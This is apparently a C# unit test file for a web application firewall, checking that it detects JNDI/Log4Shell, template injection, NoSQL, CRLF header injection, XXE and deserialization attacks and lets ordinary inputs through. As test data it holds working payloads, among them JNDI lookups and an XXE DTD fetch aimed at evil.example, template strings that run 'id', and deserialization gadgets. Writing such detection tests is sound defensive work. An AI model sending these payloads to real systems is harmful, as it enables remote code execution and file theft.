using System.Text;
using FASoft.Waf.Core.Configuration;
using FASoft.Waf.Engine.Detection;
using FASoft.Waf.UnitTests.Engine;

namespace FASoft.Waf.UnitTests.Detection;

/// <summary>The attack categories of step 64: JNDI, template injection, NoSQL, header injection, XXE, deserialization.</summary>
public class NewCategoryTests
{
    private static readonly AttackDetector Detector = new(new AttackDetectionSettings());

    private static AttackFinding? Query(string value) =>
        Detector.Inspect(new FakeRequest { QueryString = "q=" + Uri.EscapeDataString(value) });

    private static AttackFinding? Json(string json) =>
        Detector.Inspect(new FakeRequest { Method = "POST" }, new RequestBody("application/json", Encoding.UTF8.GetBytes(json)));

    // ---- JNDI / Log4Shell ----

    [Theory]
    [InlineData("${jndi:ldap://evil.example/a}")]
    [InlineData("${JNDI:RMI://evil.example/a}")]
    [InlineData("${${lower:j}ndi:ldap://evil.example/a}")]
    [InlineData("${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://evil.example/a}")]
    [InlineData("${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//evil.example/a}")]
    [InlineData("${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://evil.example/a}")]
    [InlineData("$%7Bjndi:ldap://evil.example/a%7D")]
    [InlineData("${base64:JHtqbmRpOmxkYXA6Ly9ldmlsLmV4YW1wbGUvYX0=}")]
    public void Jndi_lookups_are_detected(string payload) =>
        Assert.Equal(AttackCategory.JndiInjection, Query(payload)?.Category);

    [Fact]
    public void Lookups_that_only_produce_text_are_resolved_for_matching()
    {
        Assert.Equal("${jndi:ldap://x}", InputNormalizer.ResolveLookups("${${lower:j}${upper:N}di:${::-l}dap://x}").Replace("N", "n", StringComparison.Ordinal));
        Assert.Equal("${name} and ${env:HOME}", InputNormalizer.ResolveLookups("${name} and ${env:HOME}")); // no default value: left alone
    }

    // ---- template injection ----

    [Theory]
    [InlineData("{{7*7}}")]
    [InlineData("${7*7}")]
    [InlineData("<%= 7 * 7 %>")]
    [InlineData("#{7*7}")]
    [InlineData("{{ ''.__class__.__mro__[1].__subclasses__() }}")]
    [InlineData("{{config.items()}}")]
    [InlineData("{{self.__init__.__globals__}}")]
    [InlineData("{{ [].class.base.subclasses() }}")]
    [InlineData("${T(java.lang.Runtime).getRuntime().exec('id')}")]
    [InlineData("#{''.getClass().forName('java.lang.Runtime')}")]
    [InlineData("<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}")]
    [InlineData("{% import os %}{{ os.popen('id').read() }}")]
    public void Template_injection_is_detected(string payload) =>
        Assert.Equal(AttackCategory.TemplateInjection, Query(payload)?.Category);

    [Theory]
    [InlineData("Hello {{ name }}, your order is ready")]
    [InlineData("{{ user.firstName }} {{ user.lastName }}")]
    [InlineData("{% if user %}Welcome back{% endif %}")]
    [InlineData("Dear ${firstName}")]
    [InlineData("Total: ${amount} EUR")]
    [InlineData("#{orderNumber} confirmed")]
    [InlineData("<%= customer.name %>")]
    [InlineData("`Hello ${name}`")]
    public void Ordinary_template_text_is_not_flagged(string value) => Assert.Null(Query(value));

    // ---- NoSQL ----

    [Theory]
    [InlineData("user[$ne]=x&password[$ne]=x")]
    [InlineData("password[$regex]=.*")]
    public void Nosql_operators_in_parameter_names_are_detected(string query) =>
        Assert.Equal(AttackCategory.NoSqlInjection, Detector.Inspect(new FakeRequest { QueryString = query })?.Category);

    [Theory]
    [InlineData("""{"username":"admin","password":{"$ne":null}}""")]
    [InlineData("""{"$where":"sleep(5000)"}""")]
    [InlineData("""{"name":{"$regex":"^a"}}""")]
    public void Nosql_operators_as_json_keys_are_detected(string json) =>
        Assert.Equal(AttackCategory.NoSqlInjection, Json(json)?.Category);

    [Theory]
    [InlineData("', $where: '1 == 1'")]
    [InlineData("'; return true; var x='")]
    [InlineData("|| 1==1")]
    [InlineData("this.password.match(/.*/)")]
    public void Nosql_javascript_is_detected(string payload) =>
        Assert.Equal(AttackCategory.NoSqlInjection, Query(payload)?.Category);

    [Theory]
    [InlineData("""{"$schema":"https://json-schema.org/draft/2020-12/schema","$id":"x","$ref":"#/$defs/a"}""")]
    [InlineData("""{"$type":"Shop.Models.Order, Shop","Id":42}""")]
    [InlineData("""{"message":"Price drops to $5","filter":{"status":"open"}}""")]
    public void Ordinary_json_with_dollar_keys_is_not_flagged(string json) => Assert.Null(Json(json));

    // ---- header injection ----

    [Theory]
    [InlineData("/%0d%0aSet-Cookie:crlf=injection")]
    [InlineData("x%0aLocation: https://evil.example")]
    [InlineData("x%0D%0AContent-Length:0%0D%0A%0D%0AHTTP/1.1 200 OK")]
    [InlineData("x%E5%98%8A%E5%98%8DSet-Cookie:a=b")] // not a line break after decoding: must not throw, may pass
    public void Header_injection_in_the_query_is_detected_or_harmless(string encoded)
    {
        var finding = Detector.Inspect(new FakeRequest { QueryString = "next=" + encoded });

        if (!encoded.Contains("%E5", StringComparison.Ordinal))
        {
            Assert.Equal((AttackCategory.HeaderInjection, AttackDetector.HeaderInjectionSignatureId), (finding?.Category, finding?.SignatureId));
            Assert.DoesNotContain('\n', finding!.Snippet);
        }
    }

    [Fact]
    public void Line_breaks_in_a_body_are_not_header_injection()
    {
        var body = new RequestBody("application/x-www-form-urlencoded", "comment=Hi%0d%0aLocation:+Antwerp%0d%0aX-Mas:+soon"u8.ToArray());

        Assert.Null(Detector.Inspect(new FakeRequest { Method = "POST" }, body));
        Assert.Null(Query("line one\nPS: see you"));
    }

    // ---- XXE ----

    [Theory]
    [InlineData("""<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><foo>&xxe;</foo>""")]
    [InlineData("""<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.example/x.dtd"> %xxe;]>""")]
    [InlineData("""<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]><lolz>&lol2;</lolz>""")]
    [InlineData("""<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></foo>""")]
    public void Xml_external_entities_are_detected(string xml) =>
        Assert.Equal(AttackCategory.XmlExternalEntity,
            Detector.Inspect(new FakeRequest { Method = "POST" }, new RequestBody("application/xml", Encoding.UTF8.GetBytes(xml)))?.Category);

    [Theory]
    [InlineData("""<!DOCTYPE html><html><body><p>Hello</p></body></html>""")]
    [InlineData("""<?xml version="1.0"?><!DOCTYPE note SYSTEM "note.dtd"><note><to>Tove</to></note>""")]
    public void Ordinary_xml_is_not_flagged(string xml) =>
        Assert.Null(Detector.Inspect(new FakeRequest { Method = "POST" }, new RequestBody("application/xml", Encoding.UTF8.GetBytes(xml))));

    // ---- deserialization ----

    [Theory]
    [InlineData("rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3Rvcg")]
    [InlineData("aced0005737200176a6176612e7574696c2e5072696f72697479517565756594da")]
    [InlineData("""{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start"}""")]
    [InlineData("""{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil.example/a"}""")]
    [InlineData("""O:8:"stdClass":1:{s:4:"file";s:5:"hello";}""")]
    [InlineData("""a:1:{i:0;O:15:"Monolog\Handler":1:{s:9:"*handler";N;}}""")]
    [InlineData("!!python/object/apply:os.system [\"id\"]")]
    [InlineData("""{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}""")]
    [InlineData("/wEyAAAAAAAAAAD/////AQAAAAAAAAAMAgAAAF5NaWNyb3NvZnQuUG93ZXJTaGVsbC5FZGl0b3I=")]
    public void Serialized_objects_and_gadgets_are_detected(string payload) =>
        Assert.Equal(AttackCategory.Deserialization, Query(payload)?.Category);

    [Theory]
    [InlineData("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U")]
    [InlineData("O:8 in the morning")]
    [InlineData("Ruby on Rails !ruby tips")]
    [InlineData("The ProcessBuilder class starts processes")]
    public void Ordinary_values_are_not_taken_for_serialized_objects(string value) => Assert.Null(Query(value));

    [Fact]
    public void All_signatures_fit_in_one_combined_pattern()
    {
        // One pattern scans a clean value once; a split would scan it twice (see AttackSignatures.EnsureAutomatonLimit).
        Assert.Single(AttackSignatures.CompileCombined([.. AttackSignatures.All.Select(s => s.Pattern)]));
    }

    // ---- modes and upgrade ----

    [Fact]
    public void A_category_in_log_only_mode_is_reported_as_log_only()
    {
        var detector = new AttackDetector(new AttackDetectionSettings { JndiInjection = DetectionMode.LogOnly });

        var finding = detector.Inspect(new FakeRequest { QueryString = "q=" + Uri.EscapeDataString("${jndi:ldap://x/a}") });

        Assert.Equal((AttackCategory.JndiInjection, true), (finding?.Category, finding?.LogOnly));
    }

    [Fact]
    public void A_blocking_category_elsewhere_in_the_request_still_decides()
    {
        var detector = new AttackDetector(new AttackDetectionSettings { JndiInjection = DetectionMode.LogOnly });

        var finding = detector.Inspect(new FakeRequest { QueryString = "a=" + Uri.EscapeDataString("${jndi:ldap://x/a}") + "&b=" + Uri.EscapeDataString("' OR '1'='1") });

        Assert.Equal((AttackCategory.SqlInjection, false), (finding?.Category, finding?.LogOnly));
    }

    [Fact]
    public void A_category_that_is_off_is_not_looked_for()
    {
        var detector = new AttackDetector(new AttackDetectionSettings { JndiInjection = DetectionMode.Off });

        Assert.Null(detector.Inspect(new FakeRequest { QueryString = "q=" + Uri.EscapeDataString("${jndi:ldap://x/a}") }));
    }

    [Fact]
    public void A_new_configuration_blocks_the_new_categories()
    {
        var settings = new AttackDetectionSettings();

        Assert.All(AttackDetectionSettings.ModeCategories, c => Assert.Equal(DetectionMode.Block, settings.ModeOf(c)));
        Assert.Equal(GatewayConfiguration.CurrentSchemaVersion, GatewayConfigurationJson.Parse("{}").Configuration!.SchemaVersion);
        Assert.Equal(DetectionMode.Block, GatewayConfigurationJson.Parse("{}").Configuration!.Settings.AttackDetection.JndiInjection);
    }

    [Fact]
    public void A_version_1_configuration_starts_the_new_categories_in_log_only_mode()
    {
        var result = GatewayConfigurationJson.Parse("""{ "SchemaVersion": 1, "Settings": { "AttackDetection": { "SqlInjection": true } } }""");

        Assert.True(result.IsValid, string.Join("; ", result.Errors));
        Assert.Equal(GatewayConfiguration.CurrentSchemaVersion, result.Configuration!.SchemaVersion);
        Assert.All(AttackDetectionSettings.ModeCategories, c => Assert.Equal(DetectionMode.LogOnly, result.Configuration.Settings.AttackDetection.ModeOf(c)));
        Assert.True(result.Configuration.Settings.AttackDetection.SqlInjection);
    }

    [Fact]
    public void A_version_2_configuration_starts_only_ssrf_and_remote_file_inclusion_in_log_only_mode()
    {
        var result = GatewayConfigurationJson.Parse(
            """{ "SchemaVersion": 2, "Settings": { "AttackDetection": { "JndiInjection": "Block", "TemplateInjection": "LogOnly" } } }""");

        Assert.True(result.IsValid, string.Join("; ", result.Errors));
        var detection = result.Configuration!.Settings.AttackDetection;
        Assert.Equal(GatewayConfiguration.CurrentSchemaVersion, result.Configuration.SchemaVersion);
        Assert.Equal(
            (DetectionMode.Block, DetectionMode.LogOnly, DetectionMode.LogOnly, DetectionMode.LogOnly),
            (detection.JndiInjection, detection.TemplateInjection, detection.ServerSideRequestForgery, detection.RemoteFileInclusion));
    }

    [Fact]
    public void A_current_configuration_is_not_upgraded() =>
        Assert.Equal(DetectionMode.Block, GatewayConfigurationJson.Parse("""{ "SchemaVersion": 4 }""").Configuration!.Settings.AttackDetection.LdapInjection);

    [Fact]
    public void An_upgraded_configuration_is_written_as_the_current_version_and_keeps_its_modes()
    {
        var upgraded = GatewayConfigurationJson.Parse("""{ "SchemaVersion": 1 }""").Configuration!;
        upgraded.Settings.AttackDetection.TemplateInjection = DetectionMode.Block;

        var again = GatewayConfigurationJson.Parse(GatewayConfigurationJson.Serialize(upgraded)).Configuration!;

        Assert.Equal((DetectionMode.Block, DetectionMode.LogOnly), (again.Settings.AttackDetection.TemplateInjection, again.Settings.AttackDetection.JndiInjection));
    }
}
